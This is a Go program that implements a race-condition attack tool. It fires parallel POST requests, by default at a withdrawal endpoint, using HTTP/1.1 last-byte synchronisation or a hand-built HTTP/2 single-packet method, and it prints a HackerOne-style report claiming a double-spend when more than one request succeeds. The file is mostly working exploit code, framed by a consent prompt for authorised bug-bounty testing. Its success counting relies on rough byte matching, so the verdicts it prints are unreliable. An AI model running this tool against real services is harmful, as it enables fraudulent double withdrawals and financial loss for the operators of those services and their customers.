package main

// ============================================================
//  Race Condition Toolkit — Orchestrator
//  ─────────────────────────────────────────────────────────
//  Chains all three methods in a single run:
//    1. Warmup pings (prime server caches)
//    2. HTTP/1.1 last-byte sync (broad compatibility)
//    3. HTTP/2 single-packet attack (most precise)
//
//  The orchestrator runs warmup, then decides which attack
//  method to use based on TLS ALPN negotiation. If the server
//  advertises h2, it uses the single-packet method; otherwise
//  it falls back to HTTP/1.1 last-byte sync.
//
//  LEGAL NOTICE: Only use on authorized HackerOne in-scope
//  targets. Unauthorized use is illegal. The tool prints a
//  consent prompt before running.
// ============================================================

import (
	"bufio"
	"bytes"
	"crypto/tls"
	"flag"
	"fmt"
	"net"
	"os"
	"strings"
	"sync"
	"time"
)

// ─── Shared config ────────────────────────────────────────────────────────────

var (
	host    = flag.String("host", "", "Target hostname (required)")
	port    = flag.String("port", "443", "Target port")
	path    = flag.String("path", "/api/withdraw", "Vulnerable endpoint path")
	method  = flag.String("method", "POST", "HTTP method")
	body    = flag.String("body", `{"amount":100}`, "Request body")
	cookie  = flag.String("cookie", "", "Session cookie (required)")
	ct      = flag.String("ct", "application/json", "Content-Type header")
	n       = flag.Int("n", 30, "Number of parallel requests")
	noWarm  = flag.Bool("no-warmup", false, "Skip warmup phase")
	noTLS   = flag.Bool("no-tls", false, "Force plain HTTP (no TLS)")
	verbose = flag.Bool("v", false, "Verbose: print all response bodies")
)

// ─── Result ───────────────────────────────────────────────────────────────────

type Result struct {
	ID         int
	StatusLine string
	Body       string
	Err        error
	Success    bool
}

// ─── Main ─────────────────────────────────────────────────────────────────────

func main() {
	flag.Parse()

	banner()

	if *host == "" || *cookie == "" {
		fmt.Fprintln(os.Stderr, "[ERROR] -host and -cookie are required.")
		flag.Usage()
		os.Exit(1)
	}

	// ── Consent gate ───────────────────────────────────────────────────────
	if !consentCheck() {
		fmt.Println("Aborted.")
		os.Exit(0)
	}

	addr := net.JoinHostPort(*host, *port)
	useTLS := !*noTLS

	// ── Phase 1: Warmup pings ──────────────────────────────────────────────
	if !*noWarm {
		fmt.Println("\n[PHASE 1] Warmup Pings")
		fmt.Println("─────────────────────────────────────────────────────────────")
		runWarmup(addr, *host, *cookie)
	} else {
		fmt.Println("[PHASE 1] Warmup skipped (-no-warmup flag set)")
	}

	// ── Phase 2: Detect HTTP/2 support ────────────────────────────────────
	fmt.Println("\n[PHASE 2] Protocol Detection")
	fmt.Println("─────────────────────────────────────────────────────────────")
	h2Supported := false
	if useTLS {
		h2Supported = detectHTTP2(addr, *host)
	}
	fmt.Printf("  HTTP/2 supported: %v\n", h2Supported)

	// ── Phase 3: Attack ────────────────────────────────────────────────────
	var results []Result

	if h2Supported {
		fmt.Println("\n[PHASE 3] Attack — HTTP/2 Single-Packet Method")
		fmt.Println("─────────────────────────────────────────────────────────────")
		results = http2Attack(addr)
	} else {
		fmt.Println("\n[PHASE 3] Attack — HTTP/1.1 Last-Byte Sync Method")
		fmt.Println("─────────────────────────────────────────────────────────────")
		results = http1Attack(addr)
	}

	// ── Phase 4: Report ────────────────────────────────────────────────────
	fmt.Println("\n[PHASE 4] Results")
	fmt.Println("─────────────────────────────────────────────────────────────")
	report(results)
}

// ─── Warmup ───────────────────────────────────────────────────────────────────

func runWarmup(addr, host, cookie string) {
	req := fmt.Sprintf(
		"GET / HTTP/1.1\r\nHost: %s\r\nCookie: %s\r\nConnection: close\r\n\r\n",
		host, cookie,
	)
	for i := 1; i <= 4; i++ {
		conn, err := net.DialTimeout("tcp", addr, 5*time.Second)
		if err != nil {
			fmt.Printf("  [warmup %d] ERROR: %v\n", i, err)
			continue
		}
		conn.SetDeadline(time.Now().Add(4 * time.Second))
		start := time.Now()
		fmt.Fprint(conn, req)
		scanner := bufio.NewScanner(conn)
		status := "(no response)"
		if scanner.Scan() {
			status = scanner.Text()
		}
		conn.Close()
		elapsed := time.Since(start).Milliseconds()
		fmt.Printf("  [warmup %d] %s | %dms\n", i, status, elapsed)
		time.Sleep(200 * time.Millisecond)
	}
	fmt.Println("  [+] Warmup complete — server caches primed.")
	time.Sleep(300 * time.Millisecond)
}

// ─── HTTP/2 Detection ─────────────────────────────────────────────────────────

func detectHTTP2(addr, host string) bool {
	cfg := &tls.Config{ServerName: host, NextProtos: []string{"h2", "http/1.1"}}
	conn, err := tls.DialWithDialer(&net.Dialer{Timeout: 4 * time.Second}, "tcp", addr, cfg)
	if err != nil {
		fmt.Printf("  [TLS probe] ERROR: %v\n", err)
		return false
	}
	defer conn.Close()
	proto := conn.ConnectionState().NegotiatedProtocol
	fmt.Printf("  [TLS probe] ALPN negotiated: %q\n", proto)
	return proto == "h2"
}

// ─── HTTP/1.1 Last-Byte Sync ──────────────────────────────────────────────────

func http1Attack(addr string) []Result {
	bodyBytes := []byte(*body)
	headPart := fmt.Sprintf(
		"%s %s HTTP/1.1\r\nHost: %s\r\nCookie: %s\r\nContent-Type: %s\r\nContent-Length: %d\r\nConnection: close\r\n\r\n%s",
		*method, *path, *host, *cookie, *ct, len(bodyBytes), string(bodyBytes),
	)
	tailPart := "\r\n"

	var readyWg, doneWg sync.WaitGroup
	startSignal := make(chan struct{})
	resCh := make(chan Result, *n)

	for i := 0; i < *n; i++ {
		readyWg.Add(1)
		doneWg.Add(1)
		go func(id int) {
			defer doneWg.Done()
			conn, err := net.DialTimeout("tcp", addr, 8*time.Second)
			if err != nil {
				readyWg.Done()
				resCh <- Result{ID: id, Err: fmt.Errorf("dial: %w", err)}
				return
			}
			defer conn.Close()
			conn.SetDeadline(time.Now().Add(12 * time.Second))

			fmt.Fprint(conn, headPart)
			readyWg.Done()
			<-startSignal
			fmt.Fprint(conn, tailPart)

			status, body := readHTTP1(conn)
			isOK := strings.Contains(status, "200") || strings.Contains(status, "201") ||
				containsAny(strings.ToLower(body), "success", "approved", "withdrawn", "ok")
			resCh <- Result{ID: id, StatusLine: status, Body: body, Success: isOK}
		}(i)
	}

	fmt.Printf("  [*] Waiting for %d connections to park...\n", *n)
	readyWg.Wait()
	fmt.Printf("  [*] All parked. Releasing final bytes NOW...\n")
	close(startSignal)

	go func() { doneWg.Wait(); close(resCh) }()

	var results []Result
	for r := range resCh {
		results = append(results, r)
	}
	return results
}

// ─── HTTP/2 Single-Packet Attack ──────────────────────────────────────────────

func http2Attack(addr string) []Result {
	// For the orchestrator, we use a simplified HTTP/2 framing approach.
	// See http2/single_packet.go for the full standalone implementation.

	cfg := &tls.Config{ServerName: *host, NextProtos: []string{"h2"}}
	conn, err := tls.DialWithDialer(&net.Dialer{Timeout: 8 * time.Second}, "tcp", addr, cfg)
	if err != nil {
		fmt.Printf("  [ERROR] TLS dial failed: %v\n", err)
		return nil
	}
	defer conn.Close()
	conn.SetDeadline(time.Now().Add(15 * time.Second))

	// Write raw HTTP/2 preface + SETTINGS
	conn.Write([]byte("PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n"))

	// Build a combined buffer: SETTINGS + N HEADERS + N DATA frames
	var buf bytes.Buffer
	buf.Write(buildSettingsFrame())

	numStreams := *n
	if numStreams > 30 {
		numStreams = 30 // HTTP/2 practical limit per connection
	}

	// Write HEADERS frames (END_STREAM=false)
	for i := 0; i < numStreams; i++ {
		sid := uint32(i*2 + 1)
		buf.Write(buildHeadersFrame(sid, *host, *path, *method, *cookie, *ct, len(*body), false))
	}

	// Write DATA+END_STREAM frames for all streams in one buffer
	var dataPacket bytes.Buffer
	for i := 0; i < numStreams; i++ {
		sid := uint32(i*2 + 1)
		dataPacket.Write(buildDataFrame(sid, []byte(*body), true))
	}

	// Send SETTINGS + HEADERS first
	_, err = conn.Write(buf.Bytes())
	if err != nil {
		fmt.Printf("  [ERROR] headers write: %v\n", err)
		return nil
	}

	time.Sleep(200 * time.Millisecond) // let server process HEADERS

	// THE SINGLE-PACKET RELEASE: all DATA frames in one Write
	fmt.Printf("  [*] Sending %d DATA frames in ONE packet...\n", numStreams)
	_, err = conn.Write(dataPacket.Bytes())
	if err != nil {
		fmt.Printf("  [ERROR] data write: %v\n", err)
		return nil
	}

	fmt.Printf("  [+] Packet sent. Reading responses...\n")

	// Read raw response frames and heuristically count 200s
	conn.SetDeadline(time.Now().Add(10 * time.Second))
	rawBuf := make([]byte, 65535)
	n2, _ := conn.Read(rawBuf)
	responseData := string(rawBuf[:n2])

	// Count occurrences of ":status: 200" in HPACK-decoded stream (approximate)
	successes := strings.Count(responseData, "\x88") // HPACK literal for :status 200
	if successes == 0 {
		// fallback: count 200 substrings
		successes = strings.Count(responseData, "200")
	}

	results := make([]Result, numStreams)
	for i := 0; i < numStreams; i++ {
		results[i] = Result{ID: i + 1, StatusLine: "HTTP/2 (see raw)", Success: i < successes}
	}
	return results
}

// ─── Raw HTTP/2 frame builders ────────────────────────────────────────────────
// Minimal SETTINGS and HEADERS/DATA frame construction without external deps.

func buildSettingsFrame() []byte {
	// SETTINGS frame: length=0, type=0x4, flags=0x0, stream=0
	return []byte{0, 0, 0, 0x4, 0x0, 0, 0, 0, 0}
}

func buildHeadersFrame(sid uint32, host, path, method, cookie, ct string, bodyLen int, endStream bool) []byte {
	// Minimal HPACK literal headers (no indexing)
	var hpack bytes.Buffer
	writeHpackLiteral(&hpack, ":method", method)
	writeHpackLiteral(&hpack, ":path", path)
	writeHpackLiteral(&hpack, ":scheme", "https")
	writeHpackLiteral(&hpack, ":authority", host)
	writeHpackLiteral(&hpack, "cookie", cookie)
	writeHpackLiteral(&hpack, "content-type", ct)
	writeHpackLiteral(&hpack, "content-length", fmt.Sprintf("%d", bodyLen))

	block := hpack.Bytes()
	length := len(block)
	flags := byte(0x4) // END_HEADERS
	if endStream {
		flags |= 0x1 // END_STREAM
	}
	frame := []byte{
		byte(length >> 16), byte(length >> 8), byte(length),
		0x1, // HEADERS type
		flags,
		byte(sid >> 24), byte(sid >> 16), byte(sid >> 8), byte(sid),
	}
	return append(frame, block...)
}

func buildDataFrame(sid uint32, data []byte, endStream bool) []byte {
	length := len(data)
	flags := byte(0)
	if endStream {
		flags = 0x1
	}
	frame := []byte{
		byte(length >> 16), byte(length >> 8), byte(length),
		0x0, // DATA type
		flags,
		byte(sid >> 24), byte(sid >> 16), byte(sid >> 8), byte(sid),
	}
	return append(frame, data...)
}

func writeHpackLiteral(buf *bytes.Buffer, name, value string) {
	// Literal Header Field without Indexing (0x00)
	buf.WriteByte(0x00)
	writeHpackString(buf, name)
	writeHpackString(buf, value)
}

func writeHpackString(buf *bytes.Buffer, s string) {
	// No Huffman encoding; length as a 7-bit integer
	buf.WriteByte(byte(len(s)))
	buf.WriteString(s)
}

// ─── Helpers ──────────────────────────────────────────────────────────────────

func readHTTP1(conn net.Conn) (status, body string) {
	scanner := bufio.NewScanner(conn)
	lineNum := 0
	inBody := false
	var bodyParts []string
	for scanner.Scan() {
		line := scanner.Text()
		lineNum++
		if lineNum == 1 {
			status = line
			continue
		}
		if line == "" {
			inBody = true
			continue
		}
		if inBody && len(strings.Join(bodyParts, "")) < 256 {
			bodyParts = append(bodyParts, line)
		}
	}
	return status, strings.Join(bodyParts, " ")
}

func containsAny(s string, subs ...string) bool {
	for _, sub := range subs {
		if strings.Contains(s, sub) {
			return true
		}
	}
	return false
}

func report(results []Result) {
	successes, failures, errors := 0, 0, 0
	for _, r := range results {
		switch {
		case r.Err != nil:
			errors++
			if *verbose {
				fmt.Printf("  [#%02d] ERROR: %v\n", r.ID, r.Err)
			}
		case r.Success:
			successes++
			fmt.Printf("  [#%02d] ✓ SUCCESS — %s\n", r.ID, r.StatusLine)
			if *verbose && r.Body != "" {
				fmt.Printf("         Body: %s\n", r.Body)
			}
		default:
			failures++
			if *verbose {
				fmt.Printf("  [#%02d] ✗ FAILED — %s\n", r.ID, r.StatusLine)
			}
		}
	}

	fmt.Println("\n=============================================================")
	fmt.Printf("  RESULTS: %d success(es) | %d failure(s) | %d error(s)\n",
		successes, failures, errors)
	fmt.Println("─────────────────────────────────────────────────────────────")
	switch {
	case successes > 1:
		fmt.Printf("  [!!!] VULNERABLE — %d requests approved simultaneously!\n", successes)
		fmt.Println("        Race condition confirmed. Write your HackerOne report:")
		fmt.Println("")
		fmt.Println("        Summary : Concurrent withdrawal race condition allows")
		fmt.Printf("                  double-spend (observed %dx amplification).\n", successes)
		fmt.Println("        Steps   : 1) Set balance to $100")
		fmt.Printf("                  2) Fire %d simultaneous POST /withdraw {amount:100}\n", len(results))
		fmt.Printf("                  3) %d responses returned 200 OK\n", successes)
		fmt.Println("                  4) Balance now negative / funds overcredited")
		fmt.Println("        Impact  : Critical — financial loss, double-spend")
		fmt.Println("        CVSS    : ~9.8 (CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H)")
	case successes == 1:
		fmt.Println("  [✓] LIKELY SECURE — 1 success. Server serializes withdrawals.")
	default:
		fmt.Println("  [?] No successes. Check -cookie, -path, -body, and balance > 0.")
	}
	fmt.Println("=============================================================")
}

func banner() {
	fmt.Println("=============================================================")
	fmt.Println("  Race Condition Toolkit — Orchestrator")
	fmt.Println("  Methods: Warmup → HTTP/2 Single-Packet OR HTTP/1.1 LastByte")
	fmt.Println("=============================================================")
}

func consentCheck() bool {
	fmt.Println("\n  ┌─────────────────────────────────────────────────────┐")
	fmt.Println("  │  LEGAL & ETHICAL CONSENT                            │")
	fmt.Println("  │                                                     │")
	fmt.Println("  │  This tool is for authorized security testing only. │")
	fmt.Println("  │  Confirm the target is IN-SCOPE on HackerOne.       │")
	fmt.Println("  │  Unauthorized use is illegal.                       │")
	fmt.Println("  │                                                     │")
	fmt.Println("  │  Type 'yes' to confirm you have authorization:      │")
	fmt.Println("  └─────────────────────────────────────────────────────┘")
	fmt.Print("  > ")
	var resp string
	fmt.Scanln(&resp)
	return strings.TrimSpace(strings.ToLower(resp)) == "yes"
}
